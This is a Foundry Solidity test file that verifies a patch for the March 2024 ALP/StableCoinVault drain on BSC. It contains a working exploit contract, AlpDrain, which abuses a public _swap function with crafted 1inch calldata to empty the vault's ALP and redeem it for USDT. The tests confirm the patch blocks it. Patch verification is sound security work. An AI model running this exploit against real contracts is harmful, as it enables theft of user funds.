// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ALP / StableCoinVault drain (BSC, Mar 2024).
//
// The fix (patch/fix.diff): BasePortfolioV2._swap(tokenForSwap, aggregatorData) is
// `internal` instead of `public`. deposit/redeem/claim still call it, but it is no longer
// an external entry point. The patched runtime in patch/runtime/<address>.hex is the
// patched StableCoinVault source compiled with the on-chain contract's exact settings
// (immutables carried over); it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode. The vault proxy
// 0xD18849... delegatecalls into that implementation address.
//
// Run: _shared/run_poc.sh 2024-03-ALP_exp --match-path test/ALP_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

struct ApolloXRedeemData {
    address alpTokenOut;
    uint256 minOut;
    address tokenOut;
    bytes aggregatorData;
}

struct RedeemData {
    uint256 amount;
    address receiver;
    ApolloXRedeemData apolloXRedeemData;
}

struct RewardData {
    address token;
    uint256 amount;
}

interface IVun {
    function _swap(address tokenForSwap, bytes memory agg) external;
}

interface IPortfolio {
    function redeem(RedeemData calldata redeemData) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getVaults() external view returns (address[] memory);
    function oneInchAggregatorAddress() external view returns (address);
}

interface IAlp {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function maxRedeem(address owner) external returns (uint256 maxShares);
    function redeem(uint256 shares, RedeemData calldata redeemData) external;
}

IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IAlp constant ALP = IAlp(0x9Ad45D46e2A2ca19BBB5D5a50Df319225aD60e0d);
address constant VAULT = 0xD188492217F09D18f2B0ecE3F8948015981e961a; // StableCoinVault proxy
address constant VAULT_IMPL = 0x1EaBb7B90fac3B4143c551a02B41e741f7457EfA; // BasePortfolioV2 logic

/// The attack of test/ALP_exp.sol (the same code the Playground runs as AlpDrain),
/// moved into its own contract so it can run against both versions.
contract AlpDrain {
    IVun constant VUN = IVun(VAULT);

    // 1inch unoswapTo "pool" hooks: the crafted pool descriptor points back here.
    function swap(uint256, uint256, address, bytes memory) external {}

    function getReserves() public view returns (uint256, uint256, uint256) {
        return (1, 1, block.timestamp);
    }

    function run() external {
        uint256 vunBalance = ALP.balanceOf(VAULT);
        uint256[] memory pools = new uint256[](1);
        uint256 flagBits = 0x3b74a4600000000000000000000000000000000000000000;
        pools[0] = flagBits | uint256(uint160(address(this)));
        VUN._swap(
            address(ALP),
            abi.encodeWithSignature(
                "unoswapTo(address,address,uint256,uint256,uint256[])",
                address(this),
                address(ALP),
                vunBalance,
                0,
                pools
            )
        );
        ALP.maxRedeem(address(this));
        ALP.approve(address(ALP), vunBalance);
        RedeemData memory r;
        r.amount = vunBalance;
        r.receiver = address(this);
        r.apolloXRedeemData.alpTokenOut = address(USDT);
        r.apolloXRedeemData.minOut = 0;
        r.apolloXRedeemData.tokenOut = address(USDT);
        r.apolloXRedeemData.aggregatorData = "";
        ALP.redeem(vunBalance, r);
    }
}

/// A minimal ERC20 for the honest-redeem test's desired output token.
contract TestToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// Stand-in for the 1inch router in the honest-redeem test: the dumped fork state has
/// the router's code but none of the pools a real route would use. It does what a swap
/// does from the vault's point of view: pull `amountIn` of `tokenIn` using the allowance
/// `_swap` granted, pay out `tokenOut` 1:1 and return the output amount.
contract MockAggregator {
    function swapExact(address tokenIn, address tokenOut, uint256 amountIn) external returns (uint256) {
        IERC20Like(tokenIn).transferFrom(msg.sender, address(this), amountIn);
        IERC20Like(tokenOut).transfer(msg.sender, amountIn);
        return amountIn;
    }
}

contract ALPPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1eabb7b90fac3b4143c551a02b41e741f7457efa.hex";

    // BasePortfolioV2 storage layout (solc storageLayout of the verified source).
    uint256 constant SLOT_BALANCES = 151;
    uint256 constant SLOT_TOTAL_SUPPLY = 153;
    uint256 constant SLOT_VAULTS = 353;
    uint256 constant SLOT_ONE_INCH = 358;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 36_727_073);
        vm.label(VAULT, "StableCoinVault (proxy)");
        vm.label(VAULT_IMPL, "BasePortfolioV2 (impl)");
        vm.label(address(ALP), "ALP");
        vm.label(address(USDT), "USDT");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original implementation the public _swap() hands the vault's whole
    /// ALP balance to the attacker, who redeems it for ~10,611 USDT.
    function test_vulnerable_vaultAlpDrained() public {
        uint256 vaultAlpBefore = ALP.balanceOf(VAULT);
        AlpDrain attacker = new AlpDrain();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: vault ALP before", vaultAlpBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault ALP after", ALP.balanceOf(VAULT), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        assertEq(vaultAlpBefore, 8_693_190_985_141_166_818_414, "vault ALP at the fork block");
        assertEq(ALP.balanceOf(VAULT), 0, "vault ALP drained");
        assertEq(USDT.balanceOf(address(attacker)), 10_610_966_044_133_177_625_191, "attacker cashes out");
    }

    /// Patched: the same attack reverts at the _swap() call; the vault keeps its ALP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultAlpBefore = ALP.balanceOf(VAULT);
        AlpDrain attacker = new AlpDrain();
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_decimal_uint("patched: vault ALP before", vaultAlpBefore, 18);
        emit log_named_decimal_uint("patched: vault ALP after", ALP.balanceOf(VAULT), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        assertEq(ALP.balanceOf(VAULT), vaultAlpBefore, "vault keeps all its ALP");
        assertEq(ALP.balanceOf(address(attacker)), 0, "attacker gets no ALP");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
    }

    /// Patched: _swap() is gone from the external interface, even with harmless calldata.
    function test_patched_swapNotExternallyCallable() public {
        _applyPatch();
        vm.expectRevert(bytes(""));
        IVun(VAULT)._swap(address(USDT), "");
    }

    /// Patched: an honest share holder still redeems through the vault, and the redeem path
    /// still swaps the ApolloX output through the aggregator via the now-internal _swap().
    /// The dumped fork state only holds the vault slots the attack touched, so the test sets
    /// the vault's sub-vault list (ALP), a share balance for the user, points the aggregator
    /// slot at a 1:1 stand-in router (the real 1inch pools are not in the dump) and stubs the
    /// ApolloX reward query (its diamond facet is not in the dump either).
    function test_patched_honestRedeemSwapsThroughAggregator() public {
        _applyPatch();
        address user = makeAddr("user");
        uint256 shares = 1_000e18;

        // vaults = [ALP]; user holds half of the portfolio shares
        vm.store(VAULT, bytes32(SLOT_VAULTS), bytes32(uint256(1)));
        vm.store(VAULT, keccak256(abi.encode(SLOT_VAULTS)), bytes32(uint256(uint160(address(ALP)))));
        vm.store(VAULT, bytes32(SLOT_TOTAL_SUPPLY), bytes32(shares * 2));
        vm.store(VAULT, keccak256(abi.encode(user, SLOT_BALANCES)), bytes32(shares));

        TestToken out = new TestToken();
        MockAggregator agg = new MockAggregator();
        out.mint(address(agg), 1_000_000e18);
        vm.store(VAULT, bytes32(SLOT_ONE_INCH), bytes32(uint256(uint160(address(agg)))));
        assertEq(IPortfolio(VAULT).getVaults()[0], address(ALP));
        // The vault's updateRewards modifier asks the ALP sub-vault for pending APX rewards;
        // the ApolloX diamond's reward facet is not in the dump, so report no rewards.
        vm.mockCall(
            address(ALP), abi.encodeWithSignature("getClaimableRewards()"), abi.encode(new RewardData[](0))
        );

        uint256 vaultAlpBefore = ALP.balanceOf(VAULT);
        uint256 vaultUsdtBefore = USDT.balanceOf(VAULT);

        RedeemData memory r;
        r.amount = shares;
        r.receiver = user;
        r.apolloXRedeemData.alpTokenOut = address(USDT);
        r.apolloXRedeemData.minOut = 0;
        r.apolloXRedeemData.tokenOut = address(out);
        // the swap leg of the redeem: USDT from ApolloX -> desired token, through _swap()
        r.apolloXRedeemData.aggregatorData = abi.encodeCall(MockAggregator.swapExact, (address(USDT), address(out), 0));

        // The exact USDT amount is only known after burnAlp, so first redeem without a
        // swap on a snapshot to learn it, then redeem with the swap for that amount.
        uint256 snap = vm.snapshotState();
        RedeemData memory probe = r;
        probe.apolloXRedeemData.aggregatorData = "";
        vm.prank(user);
        IPortfolio(VAULT).redeem(probe);
        uint256 usdtOut = USDT.balanceOf(user);
        vm.revertToState(snap);
        assertGt(usdtOut, 0, "redeem pays USDT");

        r.apolloXRedeemData.aggregatorData =
            abi.encodeCall(MockAggregator.swapExact, (address(USDT), address(out), usdtOut));
        vm.prank(user);
        IPortfolio(VAULT).redeem(r);

        emit log_named_decimal_uint("patched: vault ALP before redeem", vaultAlpBefore, 18);
        emit log_named_decimal_uint("patched: vault ALP after redeem", ALP.balanceOf(VAULT), 18);
        emit log_named_decimal_uint("patched: USDT from ApolloX, swapped by _swap", usdtOut, 18);
        emit log_named_decimal_uint("patched: user received desired token", out.balanceOf(user), 18);

        assertEq(ALP.balanceOf(VAULT), vaultAlpBefore / 2, "half the sub-vault position redeemed");
        assertEq(IPortfolio(VAULT).balanceOf(user), 0, "user's shares burned");
        assertEq(IPortfolio(VAULT).totalSupply(), shares, "total supply reduced");
        assertEq(out.balanceOf(user), usdtOut, "user receives the swapped output");
        assertEq(USDT.balanceOf(address(agg)), usdtOut, "aggregator took exactly the redeemed USDT");
        assertEq(USDT.balanceOf(VAULT), vaultUsdtBefore, "no USDT left behind in the vault");
    }
}
